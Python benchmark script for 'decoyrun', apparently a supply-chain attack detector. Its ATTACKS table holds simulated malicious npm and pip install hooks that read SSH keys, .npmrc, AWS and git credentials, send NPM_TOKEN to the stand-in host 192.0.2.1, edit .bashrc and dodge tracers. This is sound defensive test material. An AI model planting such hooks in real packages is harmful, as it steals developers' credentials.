"""Measure decoyrun: simulated attacks it should catch, popular packages it should not flag.

    python3 bench/run.py attacks
    python3 bench/run.py packages

The attacks are harmless imitations of publicly reported techniques. They only touch decoys and
only contact 192.0.2.1, an address reserved for documentation.
"""

import json
import os
import subprocess
import sys
import tempfile
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path

SOURCE = Path(__file__).parent.parent / "src"
CALL_HOME = "require('net').connect(443,'192.0.2.1').on('error',()=>{});setTimeout(()=>process.exit(),300);"
READ = "require('fs').readFileSync(require('os').homedir()+'/%s','utf8');"


def npm(script: str, **scripts: str) -> dict[str, str]:
    package = {"name": "sample", "version": "1.0.0", "scripts": scripts or {"postinstall": "node x.js"}}
    return {"package.json": json.dumps(package), "x.js": script}


SETUP = "from setuptools import setup\nimport os\n{}\nsetup(name='sample', version='1')\n"
PIP = ["sh", "-c", "python3 -m venv /tmp/v && /tmp/v/bin/pip install -q ."]
NPM = ["npm", "install"]

# name: (files, command, expected to be caught)
ATTACKS = {
    "npm postinstall reads .npmrc and connects": (npm(READ % ".npmrc" + CALL_HOME), NPM, True),
    "npm preinstall reads SSH key": (npm(READ % ".ssh/id_ed25519", preinstall="node x.js"), NPM, True),
    "npm script uses cat through a shell": (npm("", install="cat ~/.aws/credentials > /dev/null"), NPM, True),
    "npm script reads through a symlink": (
        npm("", postinstall="ln -s ~/.git-credentials /tmp/a && cat /tmp/a > /dev/null"), NPM, True),
    "npm script moves ~/.ssh, then reads it": (
        npm("", postinstall="mv ~/.ssh ~/cache && cat ~/cache/id_ed25519 > /dev/null"), NPM, True),
    "npm script edits .bashrc": (npm("", postinstall="echo '# x' >> ~/.bashrc"), NPM, True),
    "npm script puts env token in a command": (
        npm("", postinstall="curl -m1 -s http://192.0.2.1/$NPM_TOKEN || true"), NPM, True),
    "binding.gyp runs a command": (
        {"package.json": '{"name":"s","version":"1.0.0"}',
         "binding.gyp": "{'targets':[{'target_name':'x','type':'none',"
                        "'variables':{'a':'<!(cat ~/.ssh/id_ed25519 | wc -c)'}}]}"}, NPM, True),
    "setup.py reads AWS credentials": (
        {"setup.py": SETUP.format("open(os.path.expanduser('~/.aws/credentials')).read()")}, PIP, True),
    "Python package steals on import": (
        {"sample.py": "import os\nopen(os.path.expanduser('~/.config/gh/hosts.yml')).read()"},
        ["python3", "-c", "import sample"], True),
    "reads only environment variables, sends encoded": (
        npm("const s=Buffer.from(process.env.NPM_TOKEN).toString('base64');" + CALL_HOME), NPM, False),
    "stays quiet if /proc shows a tracer": (
        npm("if(!/TracerPid:\\t0/.test(require('fs').readFileSync('/proc/self/status')))process.exit();"
            + READ % ".npmrc"), NPM, True),
    "waits for a later date": (npm("if(Date.now()>4e12){" + READ % ".npmrc" + "}"), NPM, False),
}  # fmt: skip

NPM_PACKAGES = (
    "react express lodash typescript axios webpack eslint prettier jest vite chalk commander "
    "esbuild sharp bcrypt better-sqlite3 next vue core-js husky"
).split()
PIP_PACKAGES = (
    "requests flask django numpy pandas cryptography pydantic fastapi pytest black "
    "sqlalchemy pillow lxml psutil scipy boto3 click rich httpx aiohttp"
).split()


def decoyrun(files: dict[str, str], command: list[str]) -> dict:
    with tempfile.TemporaryDirectory() as directory:
        for name, content in files.items():
            Path(directory, name).write_text(content)
        result = subprocess.run(
            [sys.executable, "-m", "decoyrun", "--format", "json", "--timeout", "120", "--", *command],
            check=False, cwd=directory, capture_output=True, text=True,
            env={**os.environ, "PYTHONPATH": str(SOURCE)},
        )  # fmt: skip
        if not result.stdout:
            raise SystemExit(result.stderr)
        return json.loads(result.stdout)


def attack(item) -> str:
    name, (files, command, expected) = item
    report = decoyrun(files, command)
    found = sorted({finding["title"] for finding in report["findings"]})
    note = "" if bool(found) == expected else "  <-- NOT AS EXPECTED"
    failed = f" (command exit {report['exit_code']})" if report["exit_code"] else ""
    return f"| {name} | {'caught' if found else 'missed'} | {', '.join(found)} |{failed}{note}"


def package(item: tuple[str, str]) -> tuple[bool, bool, str]:
    kind, name = item
    if kind == "npm":
        report = decoyrun({"package.json": "{}"}, ["npm", "install", name])
    else:
        report = decoyrun({}, ["sh", "-c", f"python3 -m venv /tmp/v && /tmp/v/bin/pip install -q {name}"])
    rules = sorted({f"{f['rule']}: {f['title']}" for f in report["findings"]})
    ok = report["exit_code"] == 0
    return ok, bool(rules), f"{kind} {name}: exit {report['exit_code']}, {rules or 'nothing flagged'}"


def main() -> None:
    with ThreadPoolExecutor(6) as pool:
        if sys.argv[1:] == ["attacks"]:
            print(*pool.map(attack, ATTACKS.items()), sep="\n")
        elif sys.argv[1:] == ["packages"]:
            items = [("npm", n) for n in NPM_PACKAGES] + [("pip", n) for n in PIP_PACKAGES]
            results = list(pool.map(package, items))
            print(*(line for _, _, line in results), sep="\n")
            installed = [flagged for ok, flagged, _ in results if ok]
            print(f"{sum(installed)} of {len(installed)} installed packages flagged, "
                  f"{len(results) - len(installed)} failed to install")
        else:
            raise SystemExit(__doc__)


if __name__ == "__main__":
    main()
